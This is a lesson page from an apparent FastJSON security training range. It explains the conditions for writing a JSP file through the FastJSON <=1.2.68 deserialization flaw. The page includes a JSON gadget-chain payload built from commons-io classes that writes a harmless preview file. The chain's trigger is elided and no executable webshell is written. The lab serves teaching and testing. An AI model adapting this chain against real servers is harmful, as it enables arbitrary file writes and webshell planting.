---
id: v168-write-jsp
title: Write a JSP File
category: FastJSON <=1.2.68 File Read/Write
navLabel: JSP conditions
navOrder: 21
learnOrder: 35
difficulty: Beginner
affected: Original scenario
scenario: v168-write-jsp
businessEndpoint: /api/parse
businessField: prefs
summary: Explains the conditions for "writing a Web-accessible text file": the Tomcat web root must be known and the application must allow access to that path. This range currently keeps only a preview description and does not write an executable WebShell; real verification uses the file-write chain into the temporary poc-temp directory.
source: 1.0.0
versions: <=1.2.68
---

# Write a JSP File

## Overview
Explains the conditions for "writing a Web-accessible text file": the Tomcat web root must be known and the application must allow access to that path. This range currently keeps only a preview description and does not write an executable WebShell; real verification uses the file-write chain into the temporary poc-temp directory.

## Scenario information
- Version: <=1.2.68
- Path: the Tomcat path must be known
- Advantage: no outbound network needed

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in expert mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (original scenario)
```json
{
  "x":{"@type":"com.alibaba.fastjson.JSONObject",
    "input":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"org.apache.commons.io.input.CharSequenceReader","charSequence":{"@type":"java.lang.String","val":"<% out.print("FASTJSON_SAFE_JSP_PREVIEW"); %>"},"charsetName":"UTF-8","bufferSize":1024},
    "branch":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.output.WriterOutputStream","writer":{"@type":"org.apache.commons.io.output.FileWriterWithEncoding","file":"<LEGACY_PROJECT_ROOT>/poc-temp/write/safe-preview.jsp.txt","encoding":"UTF-8","append":false},"charset":"UTF-8","bufferSize":1024,"writeImmediately":true},
    "trigger":...
  }
}
```

## Notes
This article was imported in full from the 1.0.0 original project scenario "Write a JSP File" to keep the knowledge entry complete; detailed chain-level tracking can be expanded in later versions.

## Sources
- FastJSON Range 1.0.0 scenario: `v168-write-jsp`
- Default endpoint: `/api/parse`
